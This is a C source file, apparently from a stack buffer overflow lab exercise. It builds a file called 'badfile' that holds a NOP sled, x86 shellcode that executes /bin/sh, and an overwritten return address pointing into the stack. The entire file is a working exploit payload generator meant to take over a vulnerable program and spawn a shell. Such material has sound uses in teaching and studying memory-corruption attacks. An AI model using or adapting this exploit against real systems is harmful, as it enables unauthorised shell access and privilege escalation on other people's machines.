#include <stdlib.h>
#include <stdio.h>
#include <string.h>

const char shellcode[] = \
"\x31\xc0"         /* xorl    %eax,%eax     */
"\x50"             /* pushl   %eax          */
"\x68""//sh"       /* pushl   $0x68732f2f   */
"\x68""/bin"       /* pushl   $0x6e69622f   */
"\x89\xe3"         /* movl    %esp,%ebx     */
"\x50"             /* pushl   %eax          */
"\x53"             /* pushl   %ebx          */
"\x89\xe1"         /* movl    %esp,%ecx     */
"\x99"             /* cdql                   */
"\xb0\x0b"         /* movb    $0x0b,%al     */
"\xcd\x80"         /* int     $0x80         */
;

int main(int argc, char ** argv) {
    char buffer[1024];
    FILE *badfile;

    memset(buffer, 0x90, 1024);
    memcpy(buffer + 300, shellcode, sizeof(shellcode));

    int *ptr = (int *)(buffer + 94);
    *ptr = 0xffffccce + 200;

    badfile = fopen("badfile", "w+");
    fwrite(buffer, 512, 1, badfile);
    fclose(badfile);

    printf("Completed writing\n");
    return 0;
}
